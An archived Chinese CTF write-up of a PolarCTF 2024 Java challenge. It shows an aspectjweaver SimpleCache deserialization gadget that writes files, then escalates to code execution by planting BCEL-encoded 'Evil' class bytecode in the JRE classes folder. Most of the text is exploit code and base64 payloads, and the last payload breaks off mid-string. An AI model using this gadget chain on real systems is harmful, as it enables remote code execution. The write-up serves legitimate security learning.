---
title: PolarCTF_2024秋季个人挑战赛_Java
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2024/11/PolarCTF-2024%E7%A7%8B%E5%AD%A3%E4%B8%AA%E4%BA%BA%E6%8C%91%E6%88%98%E8%B5%9B-Java
published_at: '2024-11-17'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: 前言遇到两个之前没练过的Java题类型，做一下学学 一写一个不吱声 💡 fatjar rce 根据描述肯定是存在一个任意文件写入的，看依赖有个aspectjweaver-1.9.5.jar，简单分析一下这个jar的任意文件写入
  在\org\aspectj\weaver\tools\cache\SimpleCache.c...
license: 版权归原作者所有
content_hash: sha256:88a0457e61aa64898343d8086e014f73724cc2f3d005c25e44e1b770915f1139
---

> **原文标题**：PolarCTF_2024秋季个人挑战赛_Java
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2024/11/PolarCTF-2024%E7%A7%8B%E5%AD%A3%E4%B8%AA%E4%BA%BA%E6%8C%91%E6%88%98%E8%B5%9B-Java>
> **发布日期**：2024-11-17 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

遇到两个之前没练过的Java题类型，做一下学学

# 一写一个不吱声

💡

fatjar rce

![image.png](./images/01.webp)

根据描述肯定是存在一个任意文件写入的，看依赖有个aspectjweaver-1.9.5.jar，简单分析一下这个jar的任意文件写入

在\org\aspectj\weaver\tools\cache\SimpleCache.class下有个内部类`StoreableCachingMap`

在里面的put方法中存在文件写入

```jsx
public Object put(Object key, Object value) {
    IOException e;
    try {
        e = null;
        byte[] valueBytes = (byte[])((byte[])value);
        String path;
        if (Arrays.equals(valueBytes, SimpleCache.SAME_BYTES)) {
            path = "IDEM";
        } else {
            path = this.writeToPath((String)key, valueBytes);
        }
```

跟进这个writeToPath方法

![image.png](./images/02.webp)

可以看到key作为文件名，`this.folder + File.*separator`* 作为目录，`bytes` 即put的value作为内容生成了一个文件，简单写一个payload试一下

`StoreableCachingMap` 类继承了HashMap，所以可以利用HashMap触发put

```jsx
package com.polar.ctf.payload;

import org.aspectj.weaver.tools.cache.SimpleCache;

import java.lang.reflect.Constructor;
import java.nio.charset.StandardCharsets;
import java.util.HashMap;

public class WriteFile {
    public static void main(String[] args) throws Exception{

        Class<?> aClass = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(String.class, int.class);
        declaredConstructor.setAccessible(true);
        HashMap hashmap = (HashMap) declaredConstructor.newInstance("D:\\desktop\\ctf赛题\\2024\\2024秋季个人挑战赛PolarCTF\\一写一个不吱声\\web\\com\\polar\\ctf\\payload",1);
        hashmap.put("1.txt","test".getBytes(StandardCharsets.UTF_8));

    }
}
```

![image.png](./images/03.webp)

成功写入，其实这里就可以结合CC，但是本题中没有CC依赖，所以得找个能触发put方法的，题目这里自己写了个触发put的类

![image.png](./images/04.webp)

所以利用这个readObject即可

```jsx
package com.polar.ctf.payload;

import com.polar.ctf.bean.UserBean;
import org.aspectj.weaver.tools.cache.SimpleCache;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.HashMap;

public class WriteFile {
    public static void main(String[] args) throws Exception{

        Class<?> aClass = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(String.class, int.class);
        declaredConstructor.setAccessible(true);
        Object o = declaredConstructor.newInstance("D:\\desktop\\ctf赛题\\2024\\2024秋季个人挑战赛PolarCTF\\一写一个不吱声\\web\\com\\polar\\ctf\\payload", 1);
//        hashmap.put("1.txt","efaefwafa".getBytes());

        String age = Base64.getEncoder().encodeToString("1212".getBytes());

        UserBean userBean = new UserBean("2.txt",age,o);
        byte[] bytes = serialize(userBean);

        System.out.println(Base64.getEncoder().encodeToString(bytes));
    }
    public static byte[] serialize(Object obj) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(obj);
        return baos.toByteArray();
    }
}
```

![image.png](./images/05.webp)

本地也是成功反序列化写入，任意文件写入成功了，接下来就是这个题目的重点了，fatjar下rce

本题是往classes下写一个class文件，然后利用反序列化去加载这个字节码（真实环境下classes默认不存在）

写入字节码exp

```jsx
package com.polar.ctf.payload;

import com.polar.ctf.bean.UserBean;
import com.sun.org.apache.bcel.internal.Repository;
import org.aspectj.weaver.tools.cache.SimpleCache;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Constructor;
import java.nio.charset.StandardCharsets;
import java.util.Base64;
import java.util.HashMap;

public class WriteFile {
    public static void main(String[] args) throws Exception{

        Class<?> aClass = Class.forName("org.aspectj.weaver.tools.cache.SimpleCache$StoreableCachingMap");
        Constructor<?> declaredConstructor = aClass.getDeclaredConstructor(String.class, int.class);
        declaredConstructor.setAccessible(true);
//        HashMap o = (HashMap) declaredConstructor.newInstance("/usr/lib/jvm/java-8-openjdk-amd64/jre/classes/", 1);
        Object o =  declaredConstructor.newInstance("/usr/lib/jvm/jdk1.8.0_65/jre/classes", 1);
//        hashmap.put("1.txt","efaefwafa".getBytes());

//        String age = Base64.getEncoder().encodeToString("1212".getBytes());

//        String age = "yv66vgAAADQAjgoABgBHCABICgAEAEkHAEoKAAQASwcATAoATQBOBwBPCgAIAEcHAFAKAAoAUQoACgBSCQBTAFQHAFUKAFYAVwoACABYCgBZAFoKAA4AWwoAXABdBwBeCgAUAF8IAGAIAGEHAGIKAAYAYwgAZAoABABlCgBmAGcKAAQAaAcASAcAaQEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBABJMb2NhbFZhcmlhYmxlVGFibGUBAAR0aGlzAQAKTEV2aWxFY2hvOwEABG1haW4BABYoW0xqYXZhL2xhbmcvU3RyaW5nOylWAQAJZXZpbENsYXNzAQARTGphdmEvbGFuZy9DbGFzczsBAAxldmlsSW5zdGFuY2UBABJMamF2YS9sYW5nL09iamVjdDsBAAVidG91dAEAH0xqYXZhL2lvL0J5dGVBcnJheU91dHB1dFN0cmVhbTsBAAZvYmpPdXQBABxMamF2YS9pby9PYmplY3RPdXRwdXRTdHJlYW07AQABZQEAFUxqYXZhL2xhbmcvRXhjZXB0aW9uOwEABGFyZ3MBABNbTGphdmEvbGFuZy9TdHJpbmc7AQAWTG9jYWxWYXJpYWJsZVR5cGVUYWJsZQEAFExqYXZhL2xhbmcvQ2xhc3M8Kj47AQANU3RhY2tNYXBUYWJsZQcAXgEACnJlYWRPYmplY3QBAB4oTGphdmEvaW8vT2JqZWN0SW5wdXRTdHJlYW07KVYBAANvaXMBABtMamF2YS9pby9PYmplY3RJbnB1dFN0cmVhbTsBAARjb2RlAQASTGphdmEvbGFuZy9TdHJpbmc7AQALY2xhc3NMb2FkZXIBADNMY29tL3N1bi9vcmcvYXBhY2hlL2JjZWwvaW50ZXJuYWwvdXRpbC9DbGFzc0xvYWRlcjsBAA9sb2FkQ2xhc3NNZXRob2QBABpMamF2YS9sYW5nL3JlZmxlY3QvTWV0aG9kOwEAC2xvYWRlZENsYXNzAQAKRXhjZXB0aW9ucwEAClNvdXJjZUZpbGUBAA1FdmlsRWNoby5qYXZhDAAgACEBAAhFdmlsRWNobwwAagBrAQAPamF2YS9sYW5nL0NsYXNzDABsAG0BABBqYXZhL2xhbmcvT2JqZWN0BwBuDABvAHABAB1qYXZhL2lvL0J5dGVBcnJheU91dHB1dFN0cmVhbQEAGmphdmEvaW8vT2JqZWN0T3V0cHV0U3RyZWFtDAAgAHEMAHIAcwcAdAwAdQB2AQAQamF2YS9sYW5nL1N0cmluZwcAdwwAeAB7DAB8AH0HAH4MAH8AgAwAIACBBwCCDACDAIQBABNqYXZhL2xhbmcvRXhjZXB0aW9uDACFACEBDX8kJEJDRUwkJCRsJDhiJEkkQSRBJEEkQSRBJEEkQSQ4ZFYkNWJXJFRXJFUkZmUkOGUkcSQ5OWEkWUQkQyRJJGYxUiRjMWskNDBNJGM0JGJiJDQwJGFkJElYJGFjJEIkYWRBJHYkYTJtJDg3JGUxJEEkRCQ5MyQ5OTgzJEIkYjQkZjckN2JrbyRmNmZrJGVkJGNkJGRhJGQ2diRmNSRjOSQ5NyRlOGokOTckYWUkM2UkZjckYTEkN2QkZTlrJDlmJGZhJGQ0JGJlJGY0JGwkZDQkZWUkOTNJNCRSJGFjZSR6JGY2OWdfJGNlJGRlJGZiJGRiJDdiJDlmJGNjJGNmJGZmJGZjcCREJGMwViQ3YyRhNyRhMCRpJDg3JFUkM2MkOGMkYzMkODIkcWUkTSR1OCQ4MiRhMzIkRyRyJDNjJGEyJDQwJGMyJDkwJDg0YyRLJDg2cSQ1YyRjNiRKJFokOGYkY2F4TCRjNiRlMzI0JG4kaCQ5MSRhMSRjYiRZJDk1JGMwJDg1JGM2JDk4JDhjcSRaJFQkSyRNTCR3JGE4JGMxJDk0JE1TJGFjJHYkWiQ5NiRNJDViRlo4JDNiJHYkYzMkOTEkZTAkdyRmMCQ5MCRSZFokYzEkTWYkVjQkZTIkOTQkOGMkZDNiJDdkQiQ5MCR0ZSQzYyRyJGUzaSRKJGNmJHVoJGMxJGIzJFMkOWVjJEl1JFkkOTYkZTEkZWRmJHUkOGI2JGxlJEl0JGQ5JGEzJDljJGExJHdhWCRiYyQzZiQ5MyRnJGUxJGNlJDgwNmIkUyR0JDljJGIwdSRjZCQzYyRhYTkkODY4JGU3JDk5JEJvJGMycCRaViR0bGckM2MkY2VnJGI1VCRkYSRlNHEkY2RNcyRkZCQ5YiQ5YyRlMSRkYTR3JGUyJDdiJGJieiRTJDNkJGZhJDg0JGRkJGNlJG13JGU4ZiRkZSRkOSQ4MiRlOU0kTSRkNSQ4OUltWiQ4YiQ5YiQ5YTUkayRlZjI1JGQ3bSRYJDgyViQ4NiRyRSRDJDg3JDhmJDk5dCQ1ZCRiYyQ4ZiQ3YiRUJGY2aE5jJGIzJDg4JGU2JGI2JGM2JGMxJDkxSVIkYzhJJGI2JEkkYjJVJDkwbSQ4MmwkWGQkODckbSQzYiRGJGQ5VWokOTckZjQkaSRjMyRnJHQkYmIkYjIkZTlWJDhhJGE2ZngkM2VZcFpzWiR2JGE0JGJhJG9hJGNmJGFjJGNlJGQzJDllYSQ1YiRxJGFmTHokOWEkM2UkZDUkYTckYTVzJDg4UHkkciQzY08kYzUkYTUkZWFJJGU4JHMkYTAkWiQ5NCRhNCQ5ZHF0JGJlJGNmJFEkODBVJFckZTAkODgkODkkZWJUbERMJGMyJEwkdyQ1ZSRjNEskdyQ1ZSRjNiR4JE0kaiRFZSRjY00kTCRmN2MkOGUkOTYkZTIzJGI2MyRWJDliJGUxJHAxJGRkJGI2JDNjJDNlJGViJGM1JGkkN2UyJGMzJDVkJF92JGQ4XyRiYiQ3Y3YkYWZtJDhlciRlYSQ4MVdVJGJjJDg2MyRNJGI1JGUzJGRjJGNia3R6JDk0JGNjSCRjNiRlM1QkYTkkYWEkM2IkUVckZjEkM2EkZGUkNjBYdCR0JDlhJDk0JDg1JDhhNyRmMSRXJGMzJDllJGZmJGhPJDkyJDNiJGQzJGU2JGJjTiR4ciRiMSRiOGkkZGJyJEokQyRlNXZkJE0kY2IkODUkZTMkZDkkOTgkZWIkZGIkZGUkYmUkYTMkYTAkNWNOJGNhJDgzJDhlJGUxcUckYzUkZGIkbyRkMjUkYTUkRyRUJDllJDk3JDhlJGY1JFMkdiRmNSRlZSRoJGY2ciQ4ZDAkdiRjOSRjZSRhZiRhYiQ4YSRiM3gkODckZWEkYWUkYTdGJFokcSRkYiQ4ZFkkOTQkOTgkODR3VSRiYyQ4NyRmN1UkN2MkODBzJHEkaSRkYyRkZiRhZiRlMkMkN2NEJDlkJFQkZDdJJHokM2ViWHF3JDgyJDhlJGh1JFYkZTckZjExJGYxJEUkeSQ5ZWlRJHgkZTckNWNkJDNjJGMzJDhjJHR1JGNkJGIyRCR2JCQkYTgkZjgkRSQ5ZiRhYSRmOCRNJDlmSyRmOEIkYzVFJDdjJHYkSyQ3ZSQ4OW44JGRlJGE5JGUyJHgkN2MkYWQkZTIkaCRlMSR3OGZmJGM0JGM1QSRkZCRiNCR6SiRiYWYkOWVWU3EkWiRkZjIkYWMkYmMkZjckYTAxNCRkY216SiRhMCRZJDk4cCRJJGxqSSQzZCRlMzgkZGMkZjIkSyRlNyRkYWhzJGUyTiR6aiRmNCQzYSRDNCRkZmskYjkkY2VJJGQ4JDNlJGI4JDkxJFMkZjUkbyQ5MSRiMCQ5OVckNDAkYzUxaSQ5MyRlM1BBJGEzcyRjN24kY2UkOGQkZWQkN2VBJExZJGVjJDk5JGM3ZngkOGVNJGYzJDdmJGJkJG8kbiRjMyQ5YSRiNiRhNyRJJGVjJDVkJGQxJGI5TyRjOSRmMCQ1Y1YkZjMkN2MkUE41JGM1JGQ0JGNkdVNzJGY4aCRuJGI2SiQ5NyQ3YiQ5ZCRiYSRjZSQ1ZCRkNyRmMCQ5ZiRjOCRlODEkZjEkYWUkVyRmNyRlMCR2JGQ3JGUzJHYkN2YkeSRPOXYkOWEkM2IkZGUkdiQ4NiRiNSRmNyRjMCRlMSRkNiQ4YlQkZTEkZDlHJGQyZCRkNCRhNSQ4OSRCJHYkYWQkZDYkeiRyWUwkYTdmWCRFJGYwJGQyJGUyJDhiJGJiJHM0JHQkdmYkYzQkZDJ5JDdiJGYzMVIkVWUkZjUkeFEzJGI3JDkyJGVkJDg1JGNlJGNlJGIxJE9nJHkkY2ZIJFZGJGI4cCRhOCR4MSRjYiRiMyRjOTAkYzBnOSRjZE00JDNhJGNmJGJiWmxBJFEkSSRiNEokNWQkZTUkOTkkTSRMJGM5JGQ1JDdlJHgkOWQkZjEkYzgkOTJrJDg0WiQ3ZCRjMSQ5ZGEkYzckOGIkRWQkZGUkUSQ5ZFckbSRkMFczJCQkZWYkZTYkYTYkOTEkUyRfJEokYzMkYmEkYmJjJDVkJDNjJGMyJG8kSiQ4YiRmYSQ5ZCQ4YUpRJGU0JGskZmEkQkckZDMkdiRlNyRjNmhzaVYkRlEkOGYkYzlTNEskZWRoJGMyJEckZmEkNWQkVyQ3ZiRMJGMwJGM0M080TiRhNzgkYWQkOGMkZDYkNjAkY2JVJGIwJHg5JGYxJHMkYTIkYTEkaTMkODRWJGEyJGFhJGFmJDgwJGNkJGQ4QiRhYkwkbCRVeSRlMyRGJGRmJGQzJDk1JFYkQSRkMyRhZmFBJFdlJGUxJDQwJFckYzEkRCR6JGUxUCRkOXVIWSRjOCQ4OSRmNSQ4Y3YkZTVZJHUkN2R5JDg1JEtfQSR6JHUkYjQkODQkeCRmMyRkYiRmZSRmNSRoJGYyJGJhbSQ4MSQ4ZCRiNyRiNiRjMSRiYyRkZEIkYjIkTFckZjkkYWEkOGIkZGFCeW4kYjUkZTAkODYkRCRjNCRqJHckTCRkNyRxJDg1SCQ4YUgkVURtJHEkZTQkZDNIJGEwcCQ5MyRpJDkxJG9BUiR6JHQkZDUkM2FSVSQ3ZUJNJDVieSRlOCQzYVEkciRiYyRmOCRnJGVhJGIzaCRJRyRiMlhyJGskZTEkODgkb3Qkb0okbSRiYzR5JFpVJGUyJGI4JHl3JDVjTjQkWSR2T0YkZTQkeSRlZSRMJGFmJHUkZjYkaSQ5MSRmZCRjYiQ3ZkQkZTMkZDA1NEUkOTQkeVZmJGIxJGVhJHdWJDg3JGQ3ZCRiMTYkOGJ1JGMyJGU5JGEwbyRaJGNkZyRTJDkxJGYzJGUxJGU1JGY5JGNkcyRmOCQ5N1EkN2UkYTAkciQ4YiRmNSQ4M1dEJFIkZDgkUSQzYk4kbEplJGI5JFM5WEYkYjQkOWMkY2EkYTMkYTAkOWUkY2EkZDAkRSRmMSQ5YVdiJHQkVyRhMiRMVSRlOCRjNyRvJE0kYTEkZzYkYzI4Q19oZ1EkOGJzJGE4JGMzJHIkeSRHJGU1JDhiJGhoJGMwJF8kODgkZTA3JHkkYzEkZWZ0JGQ3JGxYJDhlJDNmJGIxJEMkN2YkYTMkOTE1JGEzJDg5dWIkciRoJGMyJGckZjIkYjgkOGEkOWQkYzBqNiQ4MiRiNSRiOXY4TSQ3ZVQkZDYkODdtJGQ4TiRhN3okYjYkWCQzYiRjOCR0JHAkOGIkOWQkZDgkODU2aiRhMCQkJGI2JFkkZWQkYzQkeEMkM2YkYWIkNDAkSCRmMSRDJFkkYTIkZjAkZWYkYTckNWQkOTAkZTIkZjkkTCRiYkkkZyRhMiRhOCQ3ZSRjNSREJGI0JDkzJHUkYTYkeSRmNiQ5MFQkYTYkYzgkJCRhMiRUJDdiJHYkYWYkaCRiOCQ0MHl0QyRuJGVmQSRmNCQ2MCRseSQ3YiQ5MCRmZSRiNyRwcCQ5MyRDJGFlJDkwJGQwJHhhJGJmJDg0JDg3JEskZDQkZGYkZjgkZmIkRCRTJFMkNDAkYzVNQiQ4OSQ2MCQ5MyRkMCRYJGE0JEkkZmJzJGVkJDdkJGYwX2ckZjlqJGskWSRMJEEkQQEAMWNvbS5zdW4ub3JnLmFwYWNoZS5iY2VsLmludGVybmFsLnV0aWwuQ2xhc3NMb2FkZXIBADFjb20vc3VuL29yZy9hcGFjaGUvYmNlbC9pbnRlcm5hbC91dGlsL0NsYXNzTG9hZGVyDACGAIcBAAlsb2FkQ2xhc3MMAIgAiQcAigwAiwCMDABvAI0BABRqYXZhL2lvL1NlcmlhbGl6YWJsZQEAB2Zvck5hbWUBACUoTGphdmEvbGFuZy9TdHJpbmc7KUxqYXZhL2xhbmcvQ2xhc3M7AQAWZ2V0RGVjbGFyZWRDb25zdHJ1Y3RvcgEAMyhbTGphdmEvbGFuZy9DbGFzczspTGphdmEvbGFuZy9yZWZsZWN0L0NvbnN0cnVjdG9yOwEAHWphdmEvbGFuZy9yZWZsZWN0L0NvbnN0cnVjdG9yAQALbmV3SW5zdGFuY2UBACcoW0xqYXZhL2xhbmcvT2JqZWN0OylMamF2YS9sYW5nL09iamVjdDsBABkoTGphdmEvaW8vT3V0cHV0U3RyZWFtOylWAQALd3JpdGVPYmplY3QBABUoTGphdmEvbGFuZy9PYmplY3Q7KVYBABBqYXZhL2xhbmcvU3lzdGVtAQADb3V0AQAVTGphdmEvaW8vUHJpbnRTdHJlYW07AQAQamF2YS91dGlsL0Jhc2U2NAEACmdldEVuY29kZXIBAAdFbmNvZGVyAQAMSW5uZXJDbGFzc2VzAQAcKClMamF2YS91dGlsL0Jhc2U2NCRFbmNvZGVyOwEAC3RvQnl0ZUFycmF5AQAEKClbQgEAGGphdmEvdXRpbC9CYXNlNjQkRW5jb2RlcgEABmVuY29kZQEABihbQilbQgEABShbQilWAQATamF2YS9pby9QcmludFN0cmVhbQEAB3ByaW50bG4BABUoTGphdmEvbGFuZy9TdHJpbmc7KVYBAA9wcmludFN0YWNrVHJhY2UBAAhnZXRDbGFzcwEAEygpTGphdmEvbGFuZy9DbGFzczsBAAlnZXRNZXRob2QBAEAoTGphdmEvbGFuZy9TdHJpbmc7W0xqYXZhL2xhbmcvQ2xhc3M7KUxqYXZhL2xhbmcvcmVmbGVjdC9NZXRob2Q7AQAYamF2YS9sYW5nL3JlZmxlY3QvTWV0aG9kAQAGaW52b2tlAQA5KExqYXZhL2xhbmcvT2JqZWN0O1tMamF2YS9sYW5nL09iamVjdDspTGphdmEvbGFuZy9PYmplY3Q7AQAUKClMamF2YS9sYW5nL09iamVjdDsAIQAeAAYAAQAfAAAAAwABACAAIQABACIAAAAvAAEAAQAAAAUqtwABsQAAAAIAIwAAAAYAAQAAAAoAJAAAAAwAAQAAAAUAJQAmAAAACQAnACgAAQAiAAAA9wAFAAUAAABOEgK4AANMKwO9AAS2AAUDvQAGtgAHTbsACFm3AAlOuwAKWS23AAs6BBkELLYADLIADbsADlm4AA8ttgAQtgARtwAStgATpwAITCu2ABWxAAEAAABFAEgAFAAEACMAAAAqAAoAAAANAAYADgAWAA8AHgAQACgAEQAuABIARQAWAEgAFABJABUATQAXACQAAAA+AAYABgA/ACkAKgABABYALwArACwAAgAeACcALQAuAAMAKAAdAC8AMAAEAEkABAAxADIAAQAAAE4AMwA0AAAANQAAAAwAAQAGAD8AKQA2AAEANwAAAAkAAvcASAcAOAQAAgA5ADoAAgAiAAAAygAGAAYAAABIEhZNEhe4AAMDvQAEtgAFA70ABrYAB8AAGE4ttgAZEhoEvQAEWQMSDlO2ABs6BBkELQS9AAZZAyxTtgAcwAAEOgUZBbYAHVexAAAAAwAjAAAAGgAGAAAAGQADABsAGgAeAC4AIQBBACIARwAjACQAAAA+AAYAAABIACUAJgAAAAAASAA7ADwAAQADAEUAPQA+AAIAGgAuAD8AQAADAC4AGgBBAEIABABBAAcAQwAqAAUANQAAAAwAAQBBAAcAQwA2AAUARAAAAAQAAQAUAAIARQAAAAIARgB6AAAACgABAFkAVgB5AAk=";

        String age = "yv66vgAAADQAdAoABgAtCAAuCgAEAC8HADAKAAQAMQcAMgoAMwA0BwA1CgAIAC0HADYKAAoANwoACgA4CQA5ADoHADsKADwAPQoACAA+CgA/AEAKAA4AQQoAQgBDBwBECgAUAEUIAEYIAEcHAEgKAAYASQgASgoABABLCgBMAE0KAAQATgcALgcATwEABjxpbml0PgEAAygpVgEABENvZGUBAA9MaW5lTnVtYmVyVGFibGUBAARtYWluAQAWKFtMamF2YS9sYW5nL1N0cmluZzspVgEADVN0YWNrTWFwVGFibGUHAEQBAApyZWFkT2JqZWN0AQAeKExqYXZhL2lvL09iamVjdElucHV0U3RyZWFtOylWAQAKRXhjZXB0aW9ucwEAClNvdXJjZUZpbGUBAApFdmlsMy5qYXZhDAAgACEBAAVFdmlsMwwAUABRAQAPamF2YS9sYW5nL0NsYXNzDABSAFMBABBqYXZhL2xhbmcvT2JqZWN0BwBUDABVAFYBAB1qYXZhL2lvL0J5dGVBcnJheU91dHB1dFN0cmVhbQEAGmphdmEvaW8vT2JqZWN0T3V0cHV0U3RyZWFtDAAgAFcMAFgAWQcAWgwAWwBcAQAQamF2YS9sYW5nL1N0cmluZwcAXQwAXgBhDABiAGMHAGQMAGUAZgwAIABnBwBoDABpAGoBABNqYXZhL2xhbmcvRXhjZXB0aW9uDABrACEBDX8kJEJDRUwkJCRsJDhiJEkkQSRBJEEkQSRBJEEkQSQ4ZFYkNWJXJFRXJFUkZmUkOGUkcSQ5OWEkWUQkQyRJJGYxUiRjMWskNDBNJGM0JGJiJDQwJGFkJElYJGFjJEIkYWRBJHYkYTJtJDg3JGUxJEEkRCQ5MyQ5OTgzJEIkYjQkZjckN2JrbyRmNmZrJGVkJGNkJGRhJGQ2diRmNSRjOSQ5NyRlOGokOTckYWUkM2UkZjckYTEkN2QkZTlrJDlmJGZhJGQ0JGJlJGY0JGwkZDQkZWUkOTNJNCRSJGFjZSR6JGY2OWdfJGNlJGRlJGZiJGRiJDdiJDlmJGNjJGNmJGZmJGZjcCREJGMwViQ3YyRhNyRhMCRpJDg3JFUkM2MkOGMkYzMkODIkcWUkTSR1OCQ4MiRhMzIkRyRyJDNjJGEyJDQwJGMyJDkwJDg0YyRLJDg2cSQ1YyRjNiRKJFokOGYkY2F4TCRjNiRlMzI0JG4kaCQ5MSRhMSRjYiRZJDk1JGMwJDg1JGM2JDk4JDhjcSRaJFQkSyRNTCR3JGE4JGMxJDk0JE1TJGFjJHYkWiQ5NiRNJDViRlo4JDNiJHYkYzMkOTEkZTAkdyRmMCQ5MCRSZFokYzEkTWYkVjQkZTIkOTQkOGMkZDNiJDdkQiQ5MCR0ZSQzYyRyJGUzaSRKJGNmJHVoJGMxJGIzJFMkOWVjJEl1JFkkOTYkZTEkZWRmJHUkOGI2JGxlJEl0JGQ5JGEzJDljJGExJHdhWCRiYyQzZiQ5MyRnJGUxJGNlJDgwNmIkUyR0JDljJGIwdSRjZCQzYyRhYTkkODY4JGU3JDk5JEJvJGMycCRaViR0bGckM2MkY2VnJGI1VCRkYSRlNHEkY2RNcyRkZCQ5YiQ5YyRlMSRkYTR3JGUyJDdiJGJieiRTJDNkJGZhJDg0JGRkJGNlJG13JGU4ZiRkZSRkOSQ4MiRlOU0kTSRkNSQ4OUltWiQ4YiQ5YiQ5YTUkayRlZjI1JGQ3bSRYJDgyViQ4NiRyRSRDJDg3JDhmJDk5dCQ1ZCRiYyQ4ZiQ3YiRUJGY2aE5jJGIzJDg4JGU2JGI2JGM2JGMxJDkxSVIkYzhJJGI2JEkkYjJVJDkwbSQ4MmwkWGQkODckbSQzYiRGJGQ5VWokOTckZjQkaSRjMyRnJHQkYmIkYjIkZTlWJDhhJGE2ZngkM2VZcFpzWiR2JGE0JGJhJG9hJGNmJGFjJGNlJGQzJDllYSQ1YiRxJGFmTHokOWEkM2UkZDUkYTckYTVzJDg4UHkkciQzY08kYzUkYTUkZWFJJGU4JHMkYTAkWiQ5NCRhNCQ5ZHF0JGJlJGNmJFEkODBVJFckZTAkODgkODkkZWJUbERMJGMyJEwkdyQ1ZSRjNEskdyQ1ZSRjNiR4JE0kaiRFZSRjY00kTCRmN2MkOGUkOTYkZTIzJGI2MyRWJDliJGUxJHAxJGRkJGI2JDNjJDNlJGViJGM1JGkkN2UyJGMzJDVkJF92JGQ4XyRiYiQ3Y3YkYWZtJDhlciRlYSQ4MVdVJGJjJDg2MyRNJGI1JGUzJGRjJGNia3R6JDk0JGNjSCRjNiRlM1QkYTkkYWEkM2IkUVckZjEkM2EkZGUkNjBYdCR0JDlhJDk0JDg1JDhhNyRmMSRXJGMzJDllJGZmJGhPJDkyJDNiJGQzJGU2JGJjTiR4ciRiMSRiOGkkZGJyJEokQyRlNXZkJE0kY2IkODUkZTMkZDkkOTgkZWIkZGIkZGUkYmUkYTMkYTAkNWNOJGNhJDgzJDhlJGUxcUckYzUkZGIkbyRkMjUkYTUkRyRUJDllJDk3JDhlJGY1JFMkdiRmNSRlZSRoJGY2ciQ4ZDAkdiRjOSRjZSRhZiRhYiQ4YSRiM3gkODckZWEkYWUkYTdGJFokcSRkYiQ4ZFkkOTQkOTgkODR3VSRiYyQ4NyRmN1UkN2MkODBzJHEkaSRkYyRkZiRhZiRlMkMkN2NEJDlkJFQkZDdJJHokM2ViWHF3JDgyJDhlJGh1JFYkZTckZjExJGYxJEUkeSQ5ZWlRJHgkZTckNWNkJDNjJGMzJDhjJHR1JGNkJGIyRCR2JCQkYTgkZjgkRSQ5ZiRhYSRmOCRNJDlmSyRmOEIkYzVFJDdjJHYkSyQ3ZSQ4OW44JGRlJGE5JGUyJHgkN2MkYWQkZTIkaCRlMSR3OGZmJGM0JGM1QSRkZCRiNCR6SiRiYWYkOWVWU3EkWiRkZjIkYWMkYmMkZjckYTAxNCRkY216SiRhMCRZJDk4cCRJJGxqSSQzZCRlMzgkZGMkZjIkSyRlNyRkYWhzJGUyTiR6aiRmNCQzYSRDNCRkZmskYjkkY2VJJGQ4JDNlJGI4JDkxJFMkZjUkbyQ5MSRiMCQ5OVckNDAkYzUxaSQ5MyRlM1BBJGEzcyRjN24kY2UkOGQkZWQkN2VBJExZJGVjJDk5JGM3ZngkOGVNJGYzJDdmJGJkJG8kbiRjMyQ5YSRiNiRhNyRJJGVjJDVkJGQxJGI5TyRjOSRmMCQ1Y1YkZjMkN2MkUE41JGM1JGQ0JGNkdVNzJGY4aCRuJGI2SiQ5NyQ3YiQ5ZCRiYSRjZSQ1ZCRkNyRmMCQ5ZiRjOCRlODEkZjEkYWUkVyRmNyRlMCR2JGQ3JGUzJHYkN2YkeSRPOXYkOWEkM2IkZGUkdiQ4NiRiNSRmNyRjMCRlMSRkNiQ4YlQkZTEkZDlHJGQyZCRkNCRhNSQ4OSRCJHYkYWQkZDYkeiRyWUwkYTdmWCRFJGYwJGQyJGUyJDhiJGJiJHM0JHQkdmYkYzQkZDJ5JDdiJGYzMVIkVWUkZjUkeFEzJGI3JDkyJGVkJDg1JGNlJGNlJGIxJE9nJHkkY2ZIJFZGJGI4cCRhOCR4MSRjYiRiMyRjOTAkYzBnOSRjZE00JDNhJGNmJGJiWmxBJFEkSSRiNEokNWQkZTUkOTkkTSRMJGM5JGQ1JDdlJHgkOWQkZjEkYzgkOTJrJDg0WiQ3ZCRjMSQ5ZGEkYzckOGIkRWQkZGUkUSQ5ZFckbSRkMFczJCQkZWYkZTYkYTYkOTEkUyRfJEokYzMkYmEkYmJjJDVkJDNjJGMyJG8kSiQ4YiRmYSQ5ZCQ4YUpRJGU0JGskZmEkQkckZDMkdiRlNyRjNmhzaVYkRlEkOGYkYzlTNEskZWRoJGMyJEckZmEkNWQkVyQ3ZiRMJGMwJGM0M080TiRhNzgkYWQkOGMkZDYkNjAkY2JVJGIwJHg5JGYxJHMkYTIkYTEkaTMkODRWJGEyJGFhJGFmJDgwJGNkJGQ4QiRhYkwkbCRVeSRlMyRGJGRmJGQzJDk1JFYkQSRkMyRhZmFBJFdlJGUxJDQwJFckYzEkRCR6JGUxUCRkOXVIWSRjOCQ4OSRmNSQ4Y3YkZTVZJHUkN2R5JDg1JEtfQSR6JHUkYjQkODQkeCRmMyRkYiRmZSRmNSRoJGYyJGJhbSQ4MSQ4ZCRiNyRiNiRjMSRiYyRkZEIkYjIkTFckZjkkYWEkOGIkZGFCeW4kYjUkZTAkODYkRCRjNCRqJHckTCRkNyRxJDg1SCQ4YUgkVURtJHEkZTQkZDNIJGEwcCQ5MyRpJDkxJ